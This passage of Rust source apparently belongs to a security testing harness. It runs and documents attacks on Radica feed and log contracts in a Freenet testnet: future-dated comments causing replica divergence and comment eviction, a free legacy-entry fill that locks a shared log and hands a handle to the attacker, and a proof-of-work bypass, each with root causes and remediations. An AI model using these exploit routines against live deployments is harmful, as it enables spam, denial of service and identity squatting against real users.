        let a_after_legit_count = a_after_legit.post(&post_id_c).map(|p| p.comments.len()).unwrap_or(0);
        let a_legit_present = a_after_legit
            .post(&post_id_c)
            .map(|p| p.comments.contains_key(&legit_key_c))
            .unwrap_or(false);
        let a_lock_unchanged = a_after_legit == a_after_put;

        let meta = state.db.get_instance(&inst_a.db_id)?.map(|i| i.metadata).unwrap_or(Value::Null);
        Ok::<_, anyhow::Error>(json!({
            "inst_a": {"db_id": inst_a.db_id, "freenet_id": inst_a.freenet_id, "testnet_id": inst_a.testnet_id},
            "state_after_put_b64": base64::Engine::encode(&base64::engine::general_purpose::STANDARD, &a_after_put_bytes),
            "state_after_put": {"len": a_after_put_bytes.len(), "hash": blake3_hex(&a_after_put_bytes), "description": a_desc, "comment_count": a_count, "future_comment_count": a_future_count},
            "legit_update": {"ok": a_legit_reply.is_update_ok(), "response": response_payload(&a_legit_reply), "response_json": a_legit_reply.response, "error": a_legit_reply.error},
            "state_after_legit_b64": base64::Engine::encode(&base64::engine::general_purpose::STANDARD, &a_after_legit_bytes),
            "state_after_legit": {"len": a_after_legit_bytes.len(), "hash": blake3_hex(&a_after_legit_bytes), "description": a_after_legit_desc, "comment_count": a_after_legit_count, "legit_comment_present": a_legit_present, "state_unchanged": a_lock_unchanged},
            "import_metadata": meta,
        }))
    })
    .await?;

    let a_comment_count = aux["state_after_put"]["comment_count"].as_u64().unwrap_or(0);
    let a_future_count = aux["state_after_put"]["future_comment_count"].as_u64().unwrap_or(0);
    let a_hash = aux["state_after_put"]["hash"].as_str().unwrap_or("").to_string();
    let a_after_legit_count = aux["state_after_legit"]["comment_count"].as_u64().unwrap_or(0);
    let a_legit_present = aux["state_after_legit"]["legit_comment_present"].as_bool().unwrap_or(true);
    let a_lock_unchanged = aux["state_after_legit"]["state_unchanged"].as_bool().unwrap_or(false);
    let a_legit_ok = aux["legit_update"]["ok"].as_bool().unwrap_or(false);
    observations.push(format!(
        "node A first PUT of future state: accepted, comments={a_comment_count}, future-dated={a_future_count}, state hash {a_hash}"
    ));
    observations.push(format!(
        "node A legitimate comment update: update_ok={a_legit_ok}, comments after={a_after_legit_count}, legit_comment_present={a_legit_present}, state_unchanged={a_lock_unchanged} (accepted then evicted by the 500-comment cap)"
    ));

    // ---- Node B: same legitimate comment is kept (proves the lock is caused by future comments). ----
    let legit = rc::make_comment_legacy(keys::PEER_A_LABEL, "legit-comment-1", &post_id, "I actually commented here", now);
    let mut delta_b = rc::FeedState {
        owner: owner_hex.clone(),
        ..Default::default()
    };
    let mut dpost = post.clone();
    dpost.comments.insert(format!("{}:{}", legit.author, legit.id), legit);
    delta_b.posts.insert(post_id.clone(), dpost);
    let delta_b_bytes = delta_b.to_bytes()?;
    let b_legit_reply = send_update(&main_inst, node_b, "delta", &delta_b_bytes, BIG_TIMEOUT).await?;
    let b_after_legit_bytes = get_state_at(&main_inst, node_b).await?;
    let b_after_legit_state = rc::FeedState::from_bytes(&b_after_legit_bytes)?;
    let b_after_legit_desc = feed_compact(&b_after_legit_state, &legit_key, now);
    let b_legit_present = b_after_legit_state
        .post(&post_id)
        .map(|p| p.comments.contains_key(&legit_key))
        .unwrap_or(false);
    let b_legit_count = b_after_legit_state.post(&post_id).map(|p| p.comments.len()).unwrap_or(0);
    observations.push(format!(
        "node B same legitimate comment update: update_ok={}, comments after={b_legit_count}, legit_comment_present={b_legit_present}",
        b_legit_reply.is_update_ok()
    ));

    let states_differ = blake3_hex(&b_after_future_bytes) != a_hash;
    let proven = a_comment_count == future_count as u64
        && a_future_count == future_count as u64
        && b_dropped
        && b_future_reply.is_update_ok()
        && states_differ
        && a_legit_ok
        && a_after_legit_count == future_count as u64
        && !a_legit_present
        && b_legit_reply.is_update_ok()
        && b_legit_present
        && b_legit_count == 1;
    if proven {
        facts.push(format!(
            "FDA-R-02: first PUT of a feed state with {future_count} future-dated non-owner comments (ts now+24h) was accepted and stored on node A; delivering the same state as UpdateData::State to node B returned Ok but dropped all future comments (comments 0, state unchanged). Replica states diverge ({a_hash} vs {}).",
            blake3_hex(&b_after_future_bytes)
        ));
        facts.push(format!(
            "FDA-R-02: after the 500 future comments filled MAX_COMMENTS_PER_POST, a legitimate comment dated now was accepted by UpdateData::Delta but immediately evicted on node A (count stayed {a_after_legit_count}, legit present={a_legit_present}); the same comment was kept on node B (count {b_legit_count}), proving the lock is caused by the future-dated entries."
        ));
    }

    let result = AttackResult {
        vector_id: def.id.clone(),
        proven,
        confidence: if proven { Confidence::High } else { Confidence::Medium },
        severity: def.severity,
        title: if proven { def.name.clone() } else { format!("{} — not reproduced in this run", def.name) },
        summary: format!(
            "A feed first-PUT carrying {future_count} future-dated non-owner comments was accepted on node A ({a_future_count} future records stored); the same state delivered via Update(State) to an existing feed on node B succeeded but dropped them (0 comments, state unchanged). Node A's 500 future comments then occupied the per-post cap: a legitimate comment update succeeded but was evicted (count {a_after_legit_count}, present={a_legit_present}), while the same comment was kept on node B ({b_legit_count}). Replica states differ ({a_hash} vs {}).",
            blake3_hex(&b_after_future_bytes)
        ),
        root_cause: "validate_state merges with now=u64::MAX/2 (clock-free) so future-dated non-owner comments pass a fresh PUT; update_state uses the node clock and skips non-owner records dated > now+MAX_SKEW_MS. First PUT stores the bytes as sent, creating divergence and filling the 500-comment cap with future records that outrank honest comments in eviction.".to_string(),
        exploit_steps: steps,
        observations,
        remediation: "Apply the same future-skew check when validating a fresh state as on update (validate_state should use canonical merge with the real clock or the host should run update semantics on PUT); reject records dated beyond MAX_SKEW_MS at install time; never let future records outrank honest ones in eviction until their time arrives.".to_string(),
        target: format!(
            "radica_feed.wasm instances {} (node A, isolated) and {} (node B)",
            aux["inst_a"]["freenet_id"].as_str().unwrap_or("?"),
            main_inst.freenet_id
        ),
        facts: facts.clone(),
        evidence: {
            let state_a_bytes = base64::Engine::decode(
                &base64::engine::general_purpose::STANDARD,
                aux["state_after_put_b64"].as_str().unwrap_or(""),
            )
            .unwrap_or_default();
            let state_a_after_legit = base64::Engine::decode(
                &base64::engine::general_purpose::STANDARD,
                aux["state_after_legit_b64"].as_str().unwrap_or(""),
            )
            .unwrap_or_default();
            evidence.push(json_draft(
                EvidenceKind::Request,
                "future-divergence requests",
                &json!({
                    "node_a": {"first_put": {"freenet_instance_id": aux["inst_a"]["freenet_id"], "params_hex": params_hex, "state_len": future_bytes.len(), "state_hash": blake3_hex(&future_bytes), "future_comments": future_count, "future_ts_base": future_ts_base}},
                    "node_b": {"update_state": b_future_req},
                    "legit_comment": {"key": legit_key, "ts": now, "author": keys::pubkey_hex(keys::PEER_A_LABEL), "node_a_delta_len": delta_b_bytes.len()},
                }),
            ));
            evidence.push(json_draft(
                EvidenceKind::Response,
                "future-divergence responses",
                &json!({
                    "node_b_update_state": response_payload(&b_future_reply),
                    "node_b_after_update_state": {"description": b_after_future_desc, "state_hash": blake3_hex(&b_after_future_bytes), "future_dropped": b_dropped},
                    "node_b_legit_update": response_payload(&b_legit_reply),
                    "node_b_after_legit": {"description": b_after_legit_desc, "state_hash": blake3_hex(&b_after_legit_bytes)},
                    "node_a_legit_update": aux["legit_update"]["response"],
                    "node_a_after_legit": aux["state_after_legit"],
                    "node_a_import_metadata": aux["import_metadata"],
                }),
            ));
            evidence.push(bytes_draft(
                EvidenceKind::Artifact,
                "future-dated feed state used for first PUT (node A)",
                future_bytes.clone(),
                json!({"future_comments": future_count, "future_ts_base": future_ts_base, "post_id": post_id, "sample": future_comments_ident}),
            ));
            evidence.push(bytes_draft(
                EvidenceKind::StateAfter,
                "feed state on node A after first PUT (future comments stored)",
                state_a_bytes,
                json!({"description": aux["state_after_put"]["description"], "hash": a_hash}),
            ));
            evidence.push(bytes_draft(
                EvidenceKind::StateAfter,
                "feed state on node A after legitimate comment (evicted)",
                state_a_after_legit,
                json!({"description": aux["state_after_legit"]["description"], "hash": aux["state_after_legit"]["hash"]}),
            ));
            evidence.push(bytes_draft(
                EvidenceKind::StateAfter,
                "feed state on node B after Update(State) and legitimate comment",
                b_after_legit_bytes.clone(),
                json!({"description": b_after_legit_desc, "state_hash": blake3_hex(&b_after_legit_bytes)}),
            ));
            evidence
        },
        details: base_details(
            &main_inst,
            json!({
                "node_b": node_b,
                "node_a_testnet_id": aux["inst_a"]["testnet_id"],
                "node_a_db_id": aux["inst_a"]["db_id"],
                "future_comments": future_count,
                "future_ts_base": future_ts_base,
                "node_a": {"after_put_comments": a_comment_count, "future_comments_stored": a_future_count, "after_legit_comments": a_after_legit_count, "legit_present": a_legit_present, "state_unchanged_by_legit": a_lock_unchanged, "state_hash": a_hash},
                "node_b": {"update_ok": b_future_reply.is_update_ok(), "future_dropped": b_dropped, "comments_after": b_after_future_state.post(&post_id).map(|p| p.comments.len()).unwrap_or(999), "after_legit_comments": b_legit_count, "legit_present": b_legit_present, "state_hash": blake3_hex(&b_after_future_bytes)},
                "states_differ": states_differ,
            }),
        ),
    };
    Ok(AttackRun {
        result,
        instance_id: Some(main_inst.db_id),
    })
}

// ===========================================================================
// FDA-R-03  radica.log-shared-fill
// ===========================================================================

pub async fn attack_log_shared_fill(
    state: &Arc<AppState>,
    def: &VectorDef,
    ctx: &AttackContext,
) -> Result<AttackRun> {
    let env = AttackEnv::resolve(state, ctx).await?;
    let unique = unique_suffix("fill");
    let params = rc::handles_log_params(&unique);
    let params_hex = hex::encode(&params);
    let count = param_u64(ctx, "entries", rc::MAX_ENTRIES as u64).max(2) as usize;
    let mut evidence = Vec::new();
    let mut observations = Vec::new();
    let mut facts = Vec::new();
    let mut steps = Vec::new();

    // 1) First entry: attacker v2 handle_claim at ts=1 (12-bit PoW). This is the claim that
    //    Tier-2 fold will pick once the oracle cannot attest.
    let fill_handle = "loopholefill";
    let claim_ts1 = rc::handle_claim_entry(
        keys::ATTACKER_LABEL,
        &params_hex,
        "handle_claim:loopholefill",
        fill_handle,
        1,
    );
    // 2) The remaining entries are free legacy v=None records (no PoW), tiny bodies.
    let build_start = std::time::Instant::now();
    let mut entries: Vec<rc::LogEntry> = Vec::with_capacity(count);
    entries.push(claim_ts1.clone());
    for i in 1..count {
        let id = format!("f{i:05}");
        let e = rc::log_entry_legacy(
            keys::ATTACKER_LABEL,
            &params_hex,
            &id,
            1_700_000_000_000 + i as u64,
            "{\"type\":\"loophole:noise\"}",
        );
        entries.push(e);
    }
    let log_state = rc::log_state_from(entries.clone());
    let state_bytes = log_state.to_bytes()?;
    let build_ms = build_start.elapsed().as_millis();
    steps.push(format!(
        "Generated {count} distinct entries from one attacker key: 1 v2 handle_claim (ts=1, 12-bit PoW) + {} legacy v=None handle_release entries (no PoW, one ed25519 signature each), filling a {} byte LogState in {build_ms} ms.",
        count - 1,
        state_bytes.len()
    ));
    observations.push(format!(
        "fill state: entries={count}, bytes={}, blake3={}, build_ms={build_ms}",
        state_bytes.len(),
        blake3_hex(&state_bytes)
    ));

    // First PUT the huge state on all nodes.
    let put_start = std::time::Instant::now();
    let inst_rec = match crate::freenet::import_instance(
        state,
        &env.testnet_id,
        ImportContractRequest {
            artifact_id: LOG_HANDLES_ARTIFACT.to_string(),
            name: Some("shared log fill".to_string()),
            params_hex: Some(params_hex.clone()),
            state_hex: Some(hex::encode(&state_bytes)),
            all_nodes: true,
        },
    )
    .await
    {
        Ok(i) => i,
        Err(e) => {
            observations.push(format!("fill PUT failed: {e:#}"));
            return Err(anyhow!("shared-fill: PUT of {count} entries failed: {e:#}"));
        }
    };
    let put_ms = put_start.elapsed().as_millis();
    let inst = load_instance_ctx(state, &inst_rec.id).await?;
    let node = pick_node(ctx, &inst);
    let ws0 = inst.ws(node)?.to_string();
    let after_put = get_state_at(&inst, node).await?;
    let stored = rc::LogState::from_bytes(&after_put)?;
    let stored_count = stored.entries.len();
    observations.push(format!(
        "import/PUT accepted on nodes {:?} in {put_ms} ms; GET node {node}: entries={stored_count}, state {} bytes hash {}",
        inst_rec.imported_nodes,
        after_put.len(),
        blake3_hex(&after_put)
    ));
    steps.push(format!(
        "First-PUT the {} byte state to a fresh ownerless handles-shaped shared log (params {params_hex}); node {node} stored {stored_count} entries (state hash {}).",
        state_bytes.len(),
        blake3_hex(&after_put)
    ));

    // 3) Legitimate v2 handle_claim by the victim: must be refused with "log is full".
    let legit_claim = rc::handle_claim_entry(
        keys::VICTIM_LABEL,
        &params_hex,
        "handle_claim:loopholefill2",
        "loopholefill2",
        now_ms().saturating_sub(2_000),
    );
    let legit_delta = rc::log_state_from(vec![legit_claim.clone()]).to_bytes()?;
    let legit_req = request_payload(
        "UpdateData::Delta",
        node,
        &ws0,
        &inst.freenet_id,
        &params_hex,
        Some(&legit_delta),
        json!({"entry": "victim v2 handle_claim", "reason": "new claim against a full shared log"}),
    );
    let legit_reply = send_update(&inst, node, "delta", &legit_delta, BIG_TIMEOUT).await?;
    let legit_error = legit_reply.error.clone().unwrap_or_default();
    let legit_full = !legit_reply.is_update_ok() && legit_error.contains("log is full");
    observations.push(format!(
        "legit victim v2 handle_claim -> update_ok={}, error={legit_error:?}, log_is_full={legit_full}",
        legit_reply.is_update_ok()
    ));

    // 4) A v2 oracle handle_attest for the victim claim: also refused.
    let victim_claim_sig = legit_claim.sig.clone();
    let att = rc::HandleAttest {
        kind: "handle_attest".into(),
        owner: keys::pubkey_hex(keys::VICTIM_LABEL),
        handle: "loopholefill2".into(),
        claim_ts: legit_claim.ts,
        claim_sig: victim_claim_sig,
        observed_at: now_ms(),
    };
    let att_entry = rc::attestation_entry(ATTESTER_LABEL, &params_hex, &att, now_ms());
    let att_delta = rc::log_state_from(vec![att_entry]).to_bytes()?;
    let att_reply = send_update(&inst, node, "delta", &att_delta, BIG_TIMEOUT).await?;
    let att_error = att_reply.error.clone().unwrap_or_default();
    let att_full = !att_reply.is_update_ok() && att_error.contains("log is full");
    observations.push(format!(
        "oracle v2 handle_attest -> update_ok={}, error={att_error:?}, log_is_full={att_full}",
        att_reply.is_update_ok()
    ));

    let after_updates = get_state_at(&inst, node).await?;
    let stored_after = rc::LogState::from_bytes(&after_updates)?;
    let state_unchanged = stored_after == stored && stored_after.entries.len() == count;
    observations.push(format!(
        "after both refused writes: entries={}, state_unchanged={state_unchanged}",
        stored_after.entries.len()
    ));
    steps.push(format!(
        "Sent a legitimate v2 handle_claim and a v2 handle_attest via UpdateData::Delta: both were refused (claim: {legit_full}, attestation: {att_full}; errors {:?} / {:?}) and the state stayed at {count} entries.",
        legit_error, att_error
    ));

    // 5) Tier-2 fold over the filled log: no attestation can be published, so clients fall back to
    //    the ts=1 attacker claim.
    let folded = rc::fold_handles(&entries, &[]);
    let winner = folded.by_handle.get(fill_handle).cloned();
    let attacker_pk = keys::pubkey_hex(keys::ATTACKER_LABEL);
    let tier2_attacker = winner.as_deref() == Some(attacker_pk.as_str());
    observations.push(format!(
        "Tier-2 foldHandles on the filled log (no attestations): handle '{fill_handle}' winner={winner:?} (attacker wins={tier2_attacker})"
    ));
    steps.push(format!(
        "Because no attestation can be added, clients fall back to Tier-2 chronological foldHandles over the filled log: handle '{fill_handle}' resolves to the attacker's ts=1 claim ({tier2_attacker})."
    ));

    let proven = stored_count == count
        && after_updates == state_bytes
        && legit_full
        && att_full
        && state_unchanged
        && tier2_attacker;
    if proven {
        facts.push(format!(
            "FDA-R-03: a {}-entry / {} byte shared Radica log filled with 10k free legacy v=None entries was accepted on node {node} (instance {}); a valid victim v2 handle_claim and an oracle handle_attest both failed with 'execution error: log is full' and the state stayed unchanged.",
            count,
            state_bytes.len(),
            inst.freenet_id
        ));
        facts.push(format!(
            "FDA-R-03: because the oracle cannot publish an attestation, Tier-2 foldHandles resolves handle '{fill_handle}' to the attacker's ts=1 claim."
        ));
    }

    let result = AttackResult {
        vector_id: def.id.clone(),
        proven,
        confidence: if proven { Confidence::High } else { Confidence::Medium },
        severity: def.severity,
        title: if proven { def.name.clone() } else { format!("{} — not reproduced in this run", def.name) },
        summary: format!(
            "A fresh ownerless shared log accepted a {count}-entry / {} byte state built from one attacker key (1 v2 claim + legacy v=None entries, no PoW) in {build_ms} ms; the node stored {stored_count} entries. A legitimate victim v2 handle_claim and an oracle handle_attest then failed with 'log is full' (claim={legit_full}, attestation={att_full}) and the state was unchanged; Tier-2 foldHandles without attestations picks the attacker's ts=1 claim (attacker wins={tier2_attacker}).",
            state_bytes.len()
        ),
        root_cause: "MAX_ENTRIES=10,000 caps ownerless non-chat logs, and merge_at returns 'log is full' instead of evicting. New entries may use the legacy v=None format, which costs no proof of work (only an ed25519 signature), so filling costs ~1.4 s and 3.6 MB; no per-author quota, deletion or write ACL exists for shared logs.".to_string(),
        exploit_steps: steps,
        observations,
        remediation: "Require v2 (PoW) for new entries even when v is absent, or deprecate legacy records for new writes; add per-author quotas/eviction or a write ACL for shared logs; allow owners/moderation to prune entries; do not fall back to pure-ts Tier-2 ordering when the oracle is starved.".to_string(),
        target: format!("radica_log.wasm (shared ownerless) instance {}", inst.freenet_id),
        facts: facts.clone(),
        evidence: {
            evidence.push(json_draft(
                EvidenceKind::Request,
                "shared-log fill requests",
                &json!({
                    "fill": {"action": "Put (fresh log)", "node": node, "ws_url": ws0, "freenet_instance_id": inst.freenet_id, "params_hex": params_hex, "entries": count, "state_len": state_bytes.len(), "state_hash": blake3_hex(&state_bytes), "legacy_entries": count - 1, "v2_entries": 1, "build_ms": build_ms},
                    "legit_claim": legit_req,
                    "oracle_attestation": {"action": "UpdateData::Delta", "node": node, "state_len": att_delta.len(), "body": att.body()},
                }),
            ));
            evidence.push(json_draft(
                EvidenceKind::Response,
                "shared-log fill responses",
                &json!({
                    "import_imported_nodes": inst_rec.imported_nodes,
                    "put_ms": put_ms,
                    "stored_entries": stored_count,
                    "stored_state_hash": blake3_hex(&after_put),
                    "legit_claim": {"update_ok": legit_reply.is_update_ok(), "response": legit_reply.response, "error": legit_reply.error, "log_is_full": legit_full},
                    "oracle_attestation": {"update_ok": att_reply.is_update_ok(), "response": att_reply.response, "error": att_reply.error, "log_is_full": att_full},
                    "after_entries": stored_after.entries.len(),
                    "state_unchanged": state_unchanged,
                    "tier2_fold": {"byHandle": folded.by_handle, "winner_for_fill_handle": winner, "attacker_wins": tier2_attacker},
                }),
            ));
            evidence.push(bytes_draft(
                EvidenceKind::StateAfter,
                "filled shared-log state stored by the node",
                after_put.clone(),
                json!({"entries": stored_count, "state_hash": blake3_hex(&after_put), "first_entry": {"author": claim_ts1.author, "id": claim_ts1.id, "ts": claim_ts1.ts, "v": claim_ts1.v, "nonce": claim_ts1.nonce}, "legacy_entries": count - 1}),
            ));
            evidence
        },
        details: base_details(
            &inst,
            json!({
                "node": node,
                "entries": count,
                "state_bytes": state_bytes.len(),
                "state_hash": blake3_hex(&state_bytes),
                "build_ms": build_ms,
                "put_ms": put_ms,
                "stored_entries": stored_count,
                "legit_claim_log_full": legit_full,
                "oracle_attest_log_full": att_full,
                "legit_error": legit_error,
                "attest_error": att_error,
                "state_unchanged": state_unchanged,
                "tier2_winner": winner,
                "tier2_attacker_wins": tier2_attacker,
                "imported_nodes": inst_rec.imported_nodes,
            }),
        ),
    };
    Ok(AttackRun {
        result,
        instance_id: Some(inst.db_id),
    })
}

// ===========================================================================
// FDA-R-04/05  radica.feed-legacy-pow-bypass
// ===========================================================================

pub async fn attack_feed_legacy_pow_bypass(
    state: &Arc<AppState>,
    def: &VectorDef,
    ctx: &AttackContext,
) -> Result<AttackRun> {
    let env = AttackEnv::resolve(state, ctx).await?;
    let (inst, fresh) = existing_or_fresh_feed(
        state,
        &env,
        ctx,
        keys::VICTIM_LABEL,
        "pow",
        "feed legacy PoW bypass",
    )
    .await?;
    let node = pick_node(ctx, &inst);
    let ws0 = inst.ws(node)?.to_string();
    let owner_hex = keys::pubkey_hex(keys::VICTIM_LABEL);
    let attacker_hex = keys::pubkey_hex(keys::ATTACKER_LABEL);
    let now = now_ms();
    let mut evidence = Vec::new();
    let mut observations = Vec::new();
    let mut facts = Vec::new();
    let mut steps = Vec::new();

    let empty = get_state_at(&inst, node).await?;
    evidence.push(bytes_draft(
        EvidenceKind::StateBefore,
        "victim feed state before legacy comment/like",
        empty.clone(),
        json!({"len": empty.len(), "hash": blake3_hex(&empty)}),
    ));

    // Pick a comment id whose v=3 message (nonce=0) has < 12 leading zero bits, so the same
    // record under v=3 would be rejected for missing PoW. Then send it as legacy v=None.
    let post_id = format!("loophole-pow-post-{}", unique_suffix("p"));
    let text = "free legacy comment: no proof of work";
    let ts = now.saturating_sub(5_000);
    let mut cmt_id = String::new();
    let mut v3_pow = 0u32;
    for k in 0..1000u32 {
        let cand = format!("loophole-pow-cmt-{k}");
        let c3 = rc::make_comment_v3(keys::ATTACKER_LABEL, &owner_hex, &cand, &post_id, text, ts, false);
        let bits = rc::pow_bits(&rc::comment_msg3(&owner_hex, &c3));
        if bits < rc::POW_BITS {
            cmt_id = cand;
            v3_pow = bits;
            break;
        }
    }
    if cmt_id.is_empty() {
        return Err(anyhow!("could not find an id whose v3 message lacks PoW"));
    }
    let legacy_comment = rc::make_comment_legacy(keys::ATTACKER_LABEL, &cmt_id, &post_id, text, ts);
    let legacy_comment_key = format!("{}:{}", legacy_comment.author, legacy_comment.id);
    let legacy_msg_pow = rc::pow_bits(&rc::comment_msg2(&legacy_comment));

    // Legacy like: pick ts whose v=3 message (nonce=0) lacks PoW, then send as v=None.
    let mut like_ts = ts;
    let mut like_v3_pow = 0u32;
    for k in 0..1000u64 {
        let cand_ts = ts.saturating_sub(k);
        let (_liker, l3) = rc::make_like_v3(keys::ATTACKER_LABEL, &owner_hex, &post_id, true, cand_ts);
        let mut l3n = l3.clone();
        l3n.nonce = 0;
        let bits = rc::pow_bits(&rc::like_msg3(&owner_hex, &post_id, &attacker_hex, &l3n));
        if bits < rc::POW_BITS {
            like_ts = cand_ts;
            like_v3_pow = bits;
            break;
        }
    }
    let (liker, legacy_like) = rc::make_like_legacy(keys::ATTACKER_LABEL, &owner_hex, &post_id, true, like_ts);

    let post = rc::make_post(keys::VICTIM_LABEL, &post_id, "power-of-work bypass target", now - 60_000, true);
    let mut delta = rc::FeedState {
        owner: owner_hex.clone(),
        ..Default::default()
    };
    let mut post_with = post.clone();
    post_with.comments.insert(legacy_comment_key.clone(), legacy_comment.clone());
    post_with.likes.insert(liker.clone(), legacy_like.clone());
    delta.posts.insert(post_id.clone(), post_with);
    let delta_bytes = delta.to_bytes()?;

    let req1 = request_payload(
        "UpdateData::Delta",
        node,
        &ws0,
        &inst.freenet_id,
        &inst.params_hex,
        Some(&delta_bytes),
        json!({"post_id": post_id, "legacy_comment": {"id": cmt_id, "v": null, "nonce": 0, "v3_form_pow_bits": v3_pow, "legacy_msg_pow_bits": legacy_msg_pow}, "legacy_like": {"liker": liker, "ts": like_ts, "v": null, "nonce": 0, "v3_form_pow_bits": like_v3_pow}}),
    );
    let r1 = send_update(&inst, node, "delta", &delta_bytes, BIG_TIMEOUT).await?;
    let after1 = get_state_at(&inst, node).await?;
    let state1 = rc::FeedState::from_bytes(&after1)?;
    let stored_comment = state1.posts.get(&post_id).and_then(|p| p.comments.get(&legacy_comment_key)).cloned();
    let stored_like = state1.posts.get(&post_id).and_then(|p| p.likes.get(&liker)).cloned();
    let comment_ok = stored_comment
        .as_ref()
        .map(|c| c.v.is_none() && c.nonce == 0 && c.sig == legacy_comment.sig && c.author == attacker_hex)
        .unwrap_or(false);
    let like_ok = stored_like
        .as_ref()
        .map(|l| l.v.is_none() && l.nonce == 0 && l.liked && l.sig == legacy_like.sig)
        .unwrap_or(false);
    observations.push(format!(
        "legacy v=None comment (v3-form pow bits={v3_pow}<12) + like (v3-form pow bits={like_v3_pow}<12): update_ok={}, stored_comment={comment_ok}, stored_like={like_ok}; legacy comment signing message pow bits={legacy_msg_pow}",
        r1.is_update_ok()
    ));

    // Control: identical-shape v=3 comment with nonce=0 (no PoW) must be rejected.
    let post2_id = format!("loophole-pow-control-{}", unique_suffix("c"));
    let mut c2_id = String::new();
    let mut c2_pow = 0u32;
    for k in 0..1000u32 {
        let cand = format!("loophole-pow-v3-{k}");
        let c3 = rc::make_comment_v3(keys::ATTACKER_LABEL, &owner_hex, &cand, &post2_id, "v3 comment without work", now.saturating_sub(5_000), false);
        let bits = rc::pow_bits(&rc::comment_msg3(&owner_hex, &c3));
        if bits < rc::POW_BITS {
            c2_id = cand;
            c2_pow = bits;
            break;
        }
    }
    let c3 = rc::make_comment_v3(keys::ATTACKER_LABEL, &owner_hex, &c2_id, &post2_id, "v3 comment without work", now.saturating_sub(5_000), false);
    let post2 = rc::make_post(keys::VICTIM_LABEL, &post2_id, "v3 control target", now - 60_000, true);
    let mut delta2 = rc::FeedState {
        owner: owner_hex.clone(),
        ..Default::default()
    };
    let mut p2_with = post2.clone();
    p2_with.comments.insert(format!("{}:{}", c3.author, c3.id), c3.clone());
    delta2.posts.insert(post2_id.clone(), p2_with);
    let delta2_bytes = delta2.to_bytes()?;
    let r2 = send_update(&inst, node, "delta", &delta2_bytes, BIG_TIMEOUT).await?;
    let err2 = r2.error.clone().unwrap_or_default();
    let after2 = get_state_at(&inst, node).await?;
    let state2 = rc::FeedState::from_bytes(&after2)?;
    let v3_present = state2
        .posts
        .get(&post2_id)
        .map(|p| p.comments.contains_key(&format!("{}:{}", c3.author, c3.id)))
        .unwrap_or(false);
    let v3_rejected_pow = !r2.is_update_ok() && (err2.contains("proof of work") || err2.contains("not enough proof")) && !v3_present;
    observations.push(format!(
        "control v=3 comment (nonce=0, v3 pow bits={c2_pow}<12): update_ok={}, error={err2:?}, rejected_for_pow={v3_rejected_pow}, stored={v3_present}",
        r2.is_update_ok()
    ));
    steps.push(format!(
        "Sent a legacy v=None attacker comment (msg radica/comment/v2, nonce=0) and legacy like on a victim post: accepted (comment={comment_ok}, like={like_ok}); the same comment as v=3 (nonce=0, pow bits={v3_pow}) would fail the 12-bit PoW requirement."
    ));
    steps.push(format!(
        "Control: an equivalent v=3 attacker comment with nonce=0 was rejected with {err2:?} (not stored={}) — PoW is enforced for v=3 but skipped for v=None.",
        !v3_present
    ));

    let proven = r1.is_update_ok() && comment_ok && like_ok && v3_rejected_pow;
    if proven {
        facts.push(format!(
            "FDA-R-05: Radica feed accepted a new attacker v=None comment and like with zero proof of work (v3-form pow bits {v3_pow} / {like_v3_pow} < 12); the equivalent v=3 comment with nonce=0 was rejected with 'not enough proof of work' (instance {}).",
            inst.freenet_id
        ));
    }

    let result = AttackResult {
        vector_id: def.id.clone(),
        proven,
        confidence: if proven { Confidence::High } else { Confidence::Medium },
        severity: def.severity,
        title: if proven { def.name.clone() } else { format!("{} — not reproduced in this run", def.name) },
        summary: format!(
            "On real radica_feed.wasm, a fresh attacker comment and like with v absent (legacy message, nonce=0) were accepted on a victim feed (stored comment={comment_ok}, like={like_ok}) even though the v3 form of the same comment has only {v3_pow} leading zero bits (<12). An equivalent v=3 comment with nonce=0 was rejected with {err2:?}. Legacy records therefore bypass the 12-bit PoW anti-spam cost."
        ),
        root_cause: "check_comment/check_like select the signed message and PoW requirement from the record's optional v field: Some(3) enforces 12-bit PoW for non-owners, while v=None verifies the legacy message with no PoW at all. Nothing prevents a newly created record from omitting v.".to_string(),
        exploit_steps: steps,
        observations,
        remediation: "Require proof of work (or another write cost) for all non-owner comments/likes regardless of v, and reject new legacy-format records (only accept historical ones where already embedded in a feed, or require v=3 on updates); in the eviction ranking ensure free legacy records cannot displace v3 records.".to_string(),
        target: format!("radica_feed.wasm instance {}", inst.freenet_id),
        facts: facts.clone(),
        evidence: {
            evidence.push(json_draft(
                EvidenceKind::Request,
                "legacy pow-bypass requests",
                &json!({
                    "legacy_update": req1,
                    "v3_control_update": request_payload("UpdateData::Delta", node, &ws0, &inst.freenet_id, &inst.params_hex, Some(&delta2_bytes), json!({"post_id": post2_id, "control_comment": {"id": c2_id, "v": 3, "nonce": 0, "v3_pow_bits": c2_pow}})),
                    "legacy_comment": {"key": legacy_comment_key, "id": legacy_comment.id, "post_id": post_id, "text": text, "ts": ts, "v": null, "nonce": 0, "sig_prefix": legacy_comment.sig.chars().take(16).collect::<String>()},
                    "legacy_like": {"liker": liker, "post_id": post_id, "liked": true, "ts": like_ts, "v": null, "nonce": 0, "sig_prefix": legacy_like.sig.chars().take(16).collect::<String>()},
                }),
            ));
            evidence.push(json_draft(
                EvidenceKind::Response,
                "legacy pow-bypass responses",
                &json!({
                    "legacy_update": response_payload(&r1),
                    "stored_comment": stored_comment,
                    "stored_like": stored_like,
                    "v3_control": {"response": response_payload(&r2), "error": err2, "stored": v3_present, "rejected_for_pow": v3_rejected_pow},
                    "pow_bits": {"legacy_comment_v3_form": v3_pow, "legacy_like_v3_form": like_v3_pow, "v3_control_comment": c2_pow, "required": rc::POW_BITS, "legacy_comment_signing_msg": legacy_msg_pow},
                }),
            ));
            evidence.push(bytes_draft(
                EvidenceKind::StateAfter,
                "victim feed state after accepted legacy comment/like",
                after1.clone(),
                json!({"hash": blake3_hex(&after1), "description": feed_compact(&state1, &legacy_comment_key, now)}),
            ));
            evidence.push(bytes_draft(
                EvidenceKind::StateAfter,
                "victim feed state after rejected v3 control",
                after2.clone(),
                json!({"hash": blake3_hex(&after2)}),
            ));
            evidence
        },
        details: base_details(
            &inst,
            json!({
                "fresh_instance": fresh,
                "node": node,
                "post_id": post_id,
                "legacy_comment": {"key": legacy_comment_key, "id": cmt_id, "v": null, "nonce": 0, "v3_form_pow_bits": v3_pow},
                "legacy_like": {"liker": liker, "v": null, "nonce": 0, "v3_form_pow_bits": like_v3_pow},
                "pow_bits_required": rc::POW_BITS,
                "legacy_update_ok": r1.is_update_ok(),
                "stored_comment": comment_ok,
                "stored_like": like_ok,
